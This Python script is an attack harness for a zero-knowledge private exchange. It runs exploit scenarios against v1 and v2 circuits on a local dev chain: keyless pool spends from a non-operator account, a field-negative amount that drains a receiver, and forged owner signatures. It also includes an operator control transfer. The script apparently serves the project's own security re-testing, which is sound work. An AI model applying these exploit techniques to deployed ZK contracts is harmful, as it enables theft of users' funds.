#!/usr/bin/env python3
"""
Attack harness for the ZK exchange (Circuit v2 plan, phases A and H).

  python attacks/run_attacks.py --label v1   # baseline, against the v1 circuit/contract
  python attacks/run_attacks.py --label v2   # re-test, against the v2 circuit/contract

Threat model simulated here: the attacker already holds a full witness
(balance, salt, nonce) of the slots involved -- exactly what the prover,
the enclave or a counterparty holds today. We obtain those witnesses by
decrypting operator-encrypted states with PRIVATE_KEY; that only stands in
for "someone who has the witness". Transactions marked "attacker" are sent
from an unlocked Ganache account that is NOT the operator.

Output is mirrored to docs/evidence/attacks_<label>.txt.
WARNING: sends real transactions to the dev chain configured in .env.
"""
import argparse
import json
import os
import secrets
import subprocess
import sys
import tempfile

import ecies
from coincurve import PrivateKey as CCPrivateKey
from dotenv import load_dotenv
from web3 import Web3

HERE = os.path.dirname(os.path.abspath(__file__))
SCS = os.path.dirname(HERE)
REPO = os.path.dirname(SCS)
load_dotenv(os.path.join(SCS, ".env"))

P = 21888242871839275222246405745257275088548364400416034343698204186575808495617
LEVELS = 8
E18 = 10**18

# ---------------------------------------------------------------- output

class Tee:
    def __init__(self, path):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        self.f = open(path, "w")

    def __call__(self, *args):
        line = " ".join(str(a) for a in args)
        print(line, flush=True)
        self.f.write(line + "\n")
        self.f.flush()

log = print

# ---------------------------------------------------------------- hashing

class Daemon:
    def __init__(self):
        self.p = subprocess.Popen(["node", "hash_daemon.js"], cwd=SCS, text=True,
                                  stdin=subprocess.PIPE, stdout=subprocess.PIPE)

    def cmd(self, line):
        self.p.stdin.write(line + "\n")
        self.p.stdin.flush()
        out = self.p.stdout.readline().strip()
        if not out or out == "0" and not line.startswith(("hash", "poseidon")):
            raise RuntimeError(f"hash daemon failed on: {line.split()[0]}")
        return out

    def commit(self, token, bal, salt, nonce, owner=None):
        extra = "" if owner is None else f" {owner}"
        return self.cmd(f"commit {token} {int(bal) % P} {salt} {nonce}{extra}")

    def hash(self, l, r):
        return self.cmd(f"hash {l} {r}")

    def poseidon(self, *xs):
        return self.cmd("poseidon " + " ".join(str(int(x) % P) for x in xs))

    def pubkey(self, priv_hex):
        ax, ay = self.cmd(f"pubkey {priv_hex}").split()
        return ax, ay

    def sign(self, priv_hex, m):
        r8x, r8y, s = self.cmd(f"sign {priv_hex} {m}").split()
        return r8x, r8y, s

    def close(self):
        self.p.terminate()


def tree_levels(d, leaves):
    levels = [list(leaves)]
    for _ in range(LEVELS):
        cur = levels[-1]
        levels.append([d.hash(cur[i], cur[i + 1]) for i in range(0, len(cur), 2)])
    return levels


def merkle_proof(d, leaves, index):
    levels = tree_levels(d, leaves)
    path, idx_bits, idx = [], [], index
    for lvl in range(LEVELS):
        idx_bits.append(str(idx % 2))
        path.append(levels[lvl][idx ^ 1])
        idx //= 2
    return path, idx_bits, levels[-1][0]

# ---------------------------------------------------------------- chain

w3 = Web3(Web3.HTTPProvider(os.environ["WEB3_PROVIDER"]))
OPERATOR = Web3.to_checksum_address(os.environ["MY_ADDRESS"])
OP_PRIV = os.environ["PRIVATE_KEY"].replace("0x", "")
POOL_PUB = CCPrivateKey(bytes.fromhex(OP_PRIV)).public_key.format(False).hex()
with open(os.path.join(SCS, "ZkPrivacyExchange_abi.json")) as f:
    contract = w3.eth.contract(address=os.environ["EXCHANGE_ADDRESS"], abi=json.load(f))


def attacker_account():
    for a in w3.eth.accounts:
        if a.lower() != OPERATOR.lower():
            return a
    raise RuntimeError("no unlocked non-operator account on this chain")


def leaves_now():
    return [str(c) for c in contract.functions.getAllCommitments().call()]


def read_state(slot):
    """Operator-encrypted slot state, or None if it is encrypted to someone else."""
    blob = contract.functions.getAccountBackup(slot).call()
    if not blob:
        return None
    try:
        return json.loads(ecies.decrypt(OP_PRIV, bytes(blob)).decode())
    except Exception:
        return None


def enc_state(token, bal, salt, nonce, owner=None):
    st = {"token_id": token, "balance": str(bal), "salt": str(salt), "nonce": int(nonce)}
    if owner is not None:
        st["owner_hash"] = str(owner)
    return ecies.encrypt(POOL_PUB, json.dumps(st).encode())


def find_empty_slot(token, exclude=()):
    for slot in range(32, 256):
        if slot % 32 != token or slot in exclude:
            continue
        st = read_state(slot)
        if st and int(st["balance"]) == 0 and int(st.get("owner_hash", 0)) == 0:
            return slot, st
    raise RuntimeError(f"no operator-readable empty slot for token {token}")

# ---------------------------------------------------------------- proving

def prove(zk_input):
    with tempfile.TemporaryDirectory() as tmp:
        inp, wtns = os.path.join(tmp, "in.json"), os.path.join(tmp, "w.wtns")
        pf, pub = os.path.join(tmp, "p.json"), os.path.join(tmp, "pub.json")
        with open(inp, "w") as f:
            json.dump(zk_input, f)
        r = subprocess.run(["node", "trade_js/generate_witness.js", "trade_js/trade.wasm", inp, wtns],
                           cwd=SCS, capture_output=True, text=True)
        if r.returncode != 0:
            err = (r.stderr or r.stdout).strip().splitlines()
            msg = next((l for l in err if "Assert" in l or "Error" in l), err[-1] if err else "?")
            return None, None, f"witness generation failed: {msg.strip()}"
        r = subprocess.run(["snarkjs", "groth16", "prove", "trade_final.zkey", wtns, pf, pub],
                           cwd=SCS, capture_output=True, text=True)
        if r.returncode != 0:
            return None, None, f"prove failed: {r.stderr.strip()[-300:]}"
        with open(pf) as f1, open(pub) as f2:
            return json.load(f1), json.load(f2), None


def submit(proof, pub, enc_s, enc_r, sender):
    fn = contract.functions.executePrivateTrade(
        [int(proof["pi_a"][0]), int(proof["pi_a"][1])],
        [[int(proof["pi_b"][0][1]), int(proof["pi_b"][0][0])],
         [int(proof["pi_b"][1][1]), int(proof["pi_b"][1][0])]],
        [int(proof["pi_c"][0]), int(proof["pi_c"][1])],
        [int(x) for x in pub], enc_s, enc_r)
    try:
        fn.call({"from": sender})
    except Exception as e:
        return None, f"reverted: {e}"
    if sender.lower() == OPERATOR.lower():
        tx = fn.build_transaction({"from": sender, "gas": 3_000_000, "chainId": w3.eth.chain_id,
                                   "nonce": w3.eth.get_transaction_count(sender)})
        h = w3.eth.send_raw_transaction(w3.eth.account.sign_transaction(tx, OP_PRIV).raw_transaction)
    else:
        h = fn.transact({"from": sender, "gas": 3_000_000})
    rc = w3.eth.wait_for_transaction_receipt(h)
    return rc, None if rc.status == 1 else "mined with status 0"

# ---------------------------------------------------------------- witness building

def build_input(d, leaves, token, s_slot, s, r_slot, r, amount, fee, v2=None):
    """s / r: dicts with balance, salt, nonce (and for v2 owner_hash).
    v2: dict with sender/receiver keys + signatures, or None for the v1 circuit."""
    s_owner = r_old_owner = None
    if v2:
        s_owner = v2["sH"]
        r_old_owner = int(r.get("owner_hash", 0))
    s_path, s_idx, old_root = merkle_proof(d, leaves, s_slot)
    new_s_leaf = d.commit(token, int(s["balance"]) - amount - fee, s["salt"], int(s["nonce"]) + 1, s_owner)
    mid = list(leaves)
    mid[s_slot] = new_s_leaf
    r_path, r_idx, _ = merkle_proof(d, mid, r_slot)
    inp = {
        "tokenId": str(token), "amount": str(amount % P), "fee": str(fee % P), "oldRoot": old_root,
        "senderBalance": str(s["balance"]), "senderSalt": str(s["salt"]), "senderNonce": str(s["nonce"]),
        "senderPathElements": s_path, "senderPathIndices": s_idx,
        "receiverBalance": str(r["balance"]), "receiverSalt": str(r["salt"]), "receiverNonce": str(r["nonce"]),
        "receiverPathElements": r_path, "receiverPathIndices": r_idx,
    }
    if v2:
        inp.update({k: str(v) for k, v in v2["fields"].items()})
        inp["receiverOldOwnerHash"] = str(r_old_owner)
    return inp


def v2_fields(d, token, s_slot, s_nonce, s_key, r_nonce, r_key, amount, fee,
              s_sign_key=None, r_sign_key=None):
    """Keys are BJJ private keys (hex). *_sign_key overrides who actually signs."""
    sAx, sAy = d.pubkey(s_key)
    rAx, rAy = d.pubkey(r_key)
    sH, rH = d.poseidon(sAx, sAy), d.poseidon(rAx, rAy)
    m_s = d.poseidon(token, s_nonce, rH, amount, fee)
    m_r = d.poseidon(token, r_nonce, s_slot, amount)
    sR8x, sR8y, sS = d.sign(s_sign_key or s_key, m_s)
    rR8x, rR8y, rS = d.sign(r_sign_key or r_key, m_r)
    return {"sH": sH, "rH": rH, "fields": {
        "senderAx": sAx, "senderAy": sAy, "senderR8x": sR8x, "senderR8y": sR8y, "senderS": sS,
        "receiverAx": rAx, "receiverAy": rAy, "receiverR8x": rR8x, "receiverR8y": rR8y, "receiverS": rS}}

# ---------------------------------------------------------------- scenarios

def leaf_matches(d, slot, token, bal, salt, nonce, owner=None):
    return leaves_now()[slot] == d.commit(token, bal, salt, nonce, owner)


def run_v1(d, attacker):
    token, amt = 0, 1000 * E18

    log("\n== Attack 1: witness holder proves a pool spend and submits from a foreign account")
    pool = read_state(0)
    victim_slot, empty = find_empty_slot(token)
    log(f"   pool slot 0 balance before : {int(pool['balance']) / E18:,.2f}")
    log(f"   target (attacker) slot     : {victim_slot}, balance {int(empty['balance'])}")
    log(f"   submitting from            : {attacker} (operator is {OPERATOR})")
    inp = build_input(d, leaves_now(), token, 0, pool, victim_slot, empty, amt, 0)
    proof, pub, err = prove(inp)
    if err:
        log("   RESULT: attack failed --", err); return
    new_pool = int(pool["balance"]) - amt
    rc, err = submit(proof, pub,
                     enc_state(token, new_pool, pool["salt"], int(pool["nonce"]) + 1),
                     enc_state(token, amt, empty["salt"], int(empty["nonce"]) + 1), attacker)
    if err:
        log("   RESULT: attack failed --", err); return
    ok = leaf_matches(d, victim_slot, token, amt, empty["salt"], int(empty["nonce"]) + 1)
    log(f"   tx {rc.transactionHash.hex()} from {rc['from']} status {rc.status}")
    log(f"   on-chain leaf of slot {victim_slot} == commit(balance={amt / E18:,.0f}): {ok}")
    log("   RESULT: ATTACK SUCCEEDED -- pool funds moved without any key, by a non-operator")

    log("\n== Attack 2: field-negative amount (amount = p - k, fee = k) drains the receiver")
    k = 250 * E18
    a = {"balance": amt, "salt": empty["salt"], "nonce": int(empty["nonce"]) + 1}
    pool = read_state(0)
    log(f"   victim = pool slot 0, balance before : {int(pool['balance']) / E18:,.2f}")
    log(f"   attacker slot {victim_slot} balance before : {a['balance'] / E18:,.2f}")
    inp = build_input(d, leaves_now(), token, victim_slot, a, 0, pool, P - k, k)
    proof, pub, err = prove(inp)
    if err:
        log("   RESULT: attack failed --", err); return
    new_victim = int(pool["balance"]) - k
    rc, err = submit(proof, pub,
                     enc_state(token, a["balance"], a["salt"], a["nonce"] + 1),
                     enc_state(token, new_victim, pool["salt"], int(pool["nonce"]) + 1), attacker)
    if err:
        log("   RESULT: attack failed --", err); return
    v_ok = leaf_matches(d, 0, token, new_victim, pool["salt"], int(pool["nonce"]) + 1)
    a_ok = leaf_matches(d, victim_slot, token, a["balance"], a["salt"], a["nonce"] + 1)
    log(f"   tx {rc.transactionHash.hex()} status {rc.status}")
    log(f"   victim leaf == commit(balance - {k / E18:,.0f}): {v_ok}")
    log(f"   attacker leaf == commit(unchanged balance)  : {a_ok}")
    log("   RESULT: ATTACK SUCCEEDED -- receiver lost k, sender paid nothing")

    log("\n== Attack 3: spend without a key")
    log("   N/A in v1: leaves have no owner key at all (Attack 1 already is this attack).")


def run_v2(d, attacker):
    token, amt = 0, 1000 * E18
    op_key = os.environ.get("OPERATOR_BJJ_KEY", "").replace("0x", "")
    if not op_key:
        sys.exit("OPERATOR_BJJ_KEY missing from smart-contract-services/.env")
    user_key = secrets.token_hex(32)       # the legitimate receiver (a phone)
    thief_key = secrets.token_hex(32)      # attacker's own key
    pool = read_state(0)
    r_slot, empty = find_empty_slot(token)
    leaves = leaves_now()

    def attempt(title, amount, fee, submit_from=None, **sig_overrides):
        log(f"\n== {title}")
        v2 = v2_fields(d, token, 0, pool["nonce"], op_key, empty["nonce"], user_key,
                       amount % P, fee % P, **sig_overrides)
        inp = build_input(d, leaves, token, 0, pool, r_slot, empty, amount, fee, v2)
        proof, pub, err = prove(inp)
        if err:
            log("   RESULT: ATTACK FAILED --", err); return
        if submit_from is None:
            log("   RESULT: proof produced (unexpected for an attack)"); return
        rc, err = submit(proof, pub, b"\x00", b"\x00", submit_from)
        if err:
            log(f"   RESULT: ATTACK FAILED -- {err}")
        else:
            log(f"   RESULT: ATTACK SUCCEEDED -- tx {rc.transactionHash.hex()}")

    attempt("Attack 1: valid, fully signed proof submitted from a foreign account", amt, 0,
            submit_from=attacker)
    attempt("Attack 2: field-negative amount (amount = p - k, fee = k), all signatures valid",
            P - 250 * E18, 250 * E18)
    attempt("Attack 3a: full witness, attacker signs as sender with own key", amt, 0,
            s_sign_key=thief_key)
    attempt("Attack 3b: full witness, receiver consent forged by attacker", amt, 0,
            r_sign_key=thief_key)

    log("\n== Control: same legitimate transfer, submitted by the operator")
    v2 = v2_fields(d, token, 0, pool["nonce"], op_key, empty["nonce"], user_key, amt, 0)
    proof, pub, err = prove(build_input(d, leaves, token, 0, pool, r_slot, empty, amt, 0, v2))
    if err:
        log("   RESULT: control FAILED --", err); return
    new_pool = int(pool["balance"]) - amt
    rc, err = submit(proof, pub,
                     enc_state(token, new_pool, pool["salt"], int(pool["nonce"]) + 1, v2["sH"]),
                     enc_state(token, amt, empty["salt"], int(empty["nonce"]) + 1, v2["rH"]), OPERATOR)
    log(f"   RESULT: control {'OK -- tx ' + rc.transactionHash.hex() if not err else 'FAILED -- ' + err}")


def main():
    global log
    ap = argparse.ArgumentParser()
    ap.add_argument("--label", choices=["v1", "v2"], required=True)
    args = ap.parse_args()
    log = Tee(os.path.join(REPO, "docs", "evidence", f"attacks_{args.label}.txt"))
    if not w3.is_connected():
        sys.exit("chain not reachable")
    attacker = attacker_account()
    log(f"# Attack run '{args.label}' -- chain {w3.eth.chain_id}, block {w3.eth.block_number}")
    log(f"# contract {contract.address}, stateRoot {contract.functions.stateRoot().call()}")
    d = Daemon()
    try:
        (run_v1 if args.label == "v1" else run_v2)(d, attacker)
    finally:
        d.close()
        log(f"\n# final stateRoot {contract.functions.stateRoot().call()}")


if __name__ == "__main__":
    main()
